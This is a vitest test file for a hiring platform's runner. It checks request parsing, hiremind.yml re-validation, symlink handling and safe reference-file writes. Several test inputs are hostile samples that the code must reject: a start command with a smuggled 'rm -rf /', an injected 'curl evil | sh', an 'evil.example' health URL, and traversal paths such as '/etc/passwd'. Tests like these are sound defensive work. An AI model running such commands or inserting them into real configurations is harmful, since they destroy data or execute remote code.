import { mkdtemp, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import {
  HIREMIND_CONFIG_MAX_BYTES,
  ORG_REPO_RUNTIMES,
  staticSignalsSchema,
  type HiremindConfig,
  type RunnerRequest,
} from '@hiremind/shared';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { UnsafePathError } from './fs-safe.js';
import {
  checkOrgRepoPlan,
  checkReferenceWrites,
  checkRepoConfig,
  describeConfigCheck,
  diffConfig,
  notApplicableSignals,
  parseConfigText,
  SIGNALS_BY_RUNTIME,
} from './org-repo.js';
import { parseRequest } from './request.js';
import { API_STRATEGY, ORG_REPO_STRATEGY, strategyForRequest } from './strategy.js';

const config: HiremindConfig = {
  version: 1,
  runtime: 'python3.12',
  install: 'pip install --user -r requirements.txt',
  start: 'python -m uvicorn app.main:app --host 0.0.0.0 --port 8000',
  port: 8000,
  health: '/health',
};

const YAML = `version: 1
runtime: python3.12
install: pip install --user -r requirements.txt
start: python -m uvicorn app.main:app --host 0.0.0.0 --port 8000
port: 8000
health: /health
`;

const SHA = 'a'.repeat(40);

const base: RunnerRequest = {
  runId: '0b9f0a52-3a0e-4d8e-9a43-6a2b1f3c9d10',
  challengeId: '6f1c2d3e-4b5a-4c6d-8e7f-9a0b1c2d3e4f',
  purpose: 'VALIDATE_REFERENCE',
  template: 'API',
  workspace: { kind: 'bundle', url: 'https://r2.example.com/b.gz?sig=1' },
  hiddenTestsUrl: 'https://r2.example.com/t.bin?sig=2',
  callbackUrl: 'https://api.example.com/internal/v1/runner/runs/x/result',
  orgRepo: {
    runtime: 'python3.12',
    config,
    source: { installationId: 777, repoFullName: 'acme/bookstore', commitSha: SHA },
  },
};
const repoWorkspace = {
  kind: 'repo' as const,
  fullName: 'acme/candidate-1',
  sha: 'b'.repeat(40),
  installationId: 777,
};

describe('org_repo payload parsing', () => {
  it('accepts a VALIDATE and a GRADE payload with orgRepo (installation id on the repo workspace)', () => {
    const validate = parseRequest(JSON.stringify(base));
    expect(validate.orgRepo?.source.installationId).toBe(777);
    const grade = parseRequest(
      JSON.stringify({ ...base, purpose: 'GRADE', workspace: repoWorkspace, baseSha: SHA }),
    );
    expect(grade.workspace).toEqual(repoWorkspace);
  });

  it('rejects unknown fields, bad runtimes, bad installation ids and multi-line commands', () => {
    const bad = (orgRepo: unknown) => () => parseRequest(JSON.stringify({ ...base, orgRepo }));
    const o = base.orgRepo;
    expect(bad({ ...o, extra: 1 })).toThrow(/invalid_request: schema/);
    expect(bad({ ...o, runtime: 'ruby3' })).toThrow(/invalid_request: schema/);
    expect(bad({ ...o, source: { ...o?.source, installationId: -1 } })).toThrow(/schema/);
    expect(bad({ ...o, source: { ...o?.source, commitSha: 'HEAD' } })).toThrow(/schema/);
    expect(bad({ ...o, config: { ...config, start: 'npm start\nrm -rf /' } })).toThrow(/schema/);
    expect(bad({ ...o, config: { ...config, health: 'http://evil.example/' } })).toThrow(/schema/);
    expect(bad({ ...o, config: { ...config, workdir: '../outside' } })).toThrow(/schema/);
    expect(bad({ ...o, config: { ...config, port: 80 } })).toThrow(/schema/);
  });

  it('routes org_repo payloads to the org strategy and keeps builtin routing', () => {
    expect(strategyForRequest(base)).toBe(ORG_REPO_STRATEGY);
    expect(strategyForRequest({ template: 'API' })).toBe(API_STRATEGY);
    expect(ORG_REPO_STRATEGY.tests).toEqual(API_STRATEGY.tests);
    expect(ORG_REPO_STRATEGY.variants).toBeNull();
  });
});

describe('checkOrgRepoPlan', () => {
  it('accepts VALIDATE_* with a bundle and GRADE with a repo', () => {
    expect(checkOrgRepoPlan(base).grading).toBe(false);
    expect(checkOrgRepoPlan({ ...base, purpose: 'VALIDATE_TEMPLATE' }).config).toBe(config);
    const grade = checkOrgRepoPlan({
      ...base,
      purpose: 'GRADE',
      workspace: repoWorkspace,
      baseSha: SHA,
    });
    expect(grade).toMatchObject({ grading: true, runtime: 'python3.12' });
  });

  it('rejects mismatched or unsupported combinations', () => {
    const plan = (req: Partial<RunnerRequest>) => () => checkOrgRepoPlan({ ...base, ...req });
    expect(plan({ template: 'FULLSTACK' })).toThrow(/org_repo_template: FULLSTACK/);
    expect(plan({ purpose: 'VALIDATE_QA' })).toThrow(/purpose_not_supported/);
    expect(plan({ purpose: 'GRADE' })).toThrow(/grade_needs_repo/);
    expect(plan({ workspace: repoWorkspace })).toThrow(/validate_needs_bundle/);
    expect(plan({ baseSha: SHA })).toThrow(/base_sha_only_for_grade/);
    expect(plan({ variants: [] })).toThrow(/variants_only_for_qa/);
    expect(plan({ referenceAppUrl: 'https://r2.example.com/x' })).toThrow(/reference_app/);
    expect(
      plan({
        orgRepo: { ...(base.orgRepo as NonNullable<RunnerRequest['orgRepo']>), runtime: 'java21' },
      }),
    ).toThrow(/org_repo_runtime_mismatch/);
    expect(plan({ orgRepo: undefined })).toThrow(/org_repo_missing/);
  });
});

describe('hiremind.yml re-validation', () => {
  let tmp: string;
  beforeEach(async () => {
    tmp = await mkdtemp(path.join(tmpdir(), 'hm-cfg-'));
  });
  afterEach(async () => {
    await rm(tmp, { recursive: true, force: true });
  });

  it('parses valid YAML and rejects aliases, duplicate keys, unknown fields and bad values', () => {
    expect(parseConfigText(YAML)).toEqual(config);
    expect(parseConfigText(`${YAML}extra: 1\n`)).toBeNull();
    expect(parseConfigText(`${YAML}port: 9000\n`)).toBeNull();
    expect(parseConfigText('a: &x 1\nb: *x\n')).toBeNull();
    expect(parseConfigText(YAML.replace('port: 8000', 'port: "8000"'))).toBeNull();
    expect(parseConfigText(': : :')).toBeNull();
  });

  it('reports match, mismatch (field names only), missing and invalid', async () => {
    const file = path.join(tmp, 'hiremind.yml');
    expect(await checkRepoConfig(tmp, config)).toEqual({ status: 'missing' });
    await writeFile(file, YAML);
    expect(await checkRepoConfig(tmp, config)).toEqual({ status: 'match' });
    await writeFile(
      file,
      YAML.replace('port: 8000', 'port: 4000').replace('python -m', 'curl evil | sh; python -m'),
    );
    const mismatch = await checkRepoConfig(tmp, config);
    expect(mismatch).toEqual({ status: 'mismatch', fields: ['start', 'port'] });
    const line = describeConfigCheck(mismatch);
    expect(line).toContain('(start, port)');
    expect(line).toContain('using the validated config from the request');
    expect(line).not.toContain('evil');
    await writeFile(file, 'version: [');
    expect(await checkRepoConfig(tmp, config)).toEqual({ status: 'invalid' });
    await writeFile(file, `${YAML}#${'x'.repeat(HIREMIND_CONFIG_MAX_BYTES)}\n`);
    expect(await checkRepoConfig(tmp, config)).toEqual({ status: 'invalid' });
  });

  it('never follows a symlinked hiremind.yml', async () => {
    const real = path.join(tmp, 'real.yml');
    await writeFile(real, YAML);
    await symlink(real, path.join(tmp, 'hiremind.yml'));
    expect(await checkRepoConfig(tmp, config)).toEqual({ status: 'missing' });
  });

  it('diffConfig compares every field, including an added workdir', () => {
    expect(diffConfig(config, { ...config })).toEqual([]);
    expect(diffConfig(config, { ...config, workdir: 'api', runtime: 'node22' })).toEqual([
      'runtime',
      'workdir',
    ]);
  });

  it('diffConfig compares inline stories by value (own challenge)', () => {
    const stories = [
      {
        id: 'HU-1',
        title: 'Restock',
        description: 'As a clerk I want to restock books.',
        criteria: [{ given: 'a book', when: 'I restock it', then: 'its stock grows' }],
      },
    ];
    expect(
      diffConfig({ ...config, stories }, { ...config, stories: structuredClone(stories) }),
    ).toEqual([]);
    expect(diffConfig({ ...config, stories }, { ...config, stories: 'docs/hu.md' })).toEqual([
      'stories',
    ]);
  });
});

describe('checkReferenceWrites', () => {
  it('accepts plain relative files under the snapshot', () => {
    const files = [
      { path: 'app/main.py', content: 'x' },
      { path: 'src/main/java/com/acme/Main.java', content: 'y' },
    ];
    expect(checkReferenceWrites(files)).toEqual(files);
  });

  it('rejects traversal, absolute paths, .git, .github, hiremind.yml and too many files', () => {
    for (const p of [
      '../x',
      'a/../../x',
      '/etc/passwd',
      '.git/config',
      '.github/workflows/x.yml',
      '.GitHub/x',
      'hiremind.yml',
      'HireMind.yml',
      'a//b',
      'a\\b',
      'with space.txt',
    ]) {
      expect(() => checkReferenceWrites([{ path: p, content: '' }]), p).toThrow(UnsafePathError);
    }
    const many = Array.from({ length: 41 }, (_, i) => ({ path: `f${String(i)}.txt`, content: '' }));
    expect(() => checkReferenceWrites(many)).toThrow(UnsafePathError);
  });
});

describe('signals per runtime', () => {
  it('Node runs every signal; Python and Java skip the Node-only tools', () => {
    expect(Object.values(SIGNALS_BY_RUNTIME.node22).every((v) => v === 'run')).toBe(true);
    for (const runtime of ['python3.12', 'java21'] as const) {
      expect(SIGNALS_BY_RUNTIME[runtime]).toMatchObject({
        typescript: 'not_applicable',
        eslint: 'not_applicable',
        candidateTests: 'not_applicable',
        npmAudit: 'not_applicable',
        secrets: 'run',
        commits: 'run',
      });
    }
    expect(Object.keys(SIGNALS_BY_RUNTIME).sort()).toEqual([...ORG_REPO_RUNTIMES].sort());
  });

  it('not-applicable sections are valid `skipped` signals (never `error`)', () => {
    expect(notApplicableSignals('node22')).toEqual({});
    const skipped = notApplicableSignals('java21');
    expect(staticSignalsSchema.parse(skipped)).toEqual(skipped);
    expect(Object.values(skipped).map((s) => s?.status)).toEqual([
      'skipped',
      'skipped',
      'skipped',
      'skipped',
    ]);
  });
});
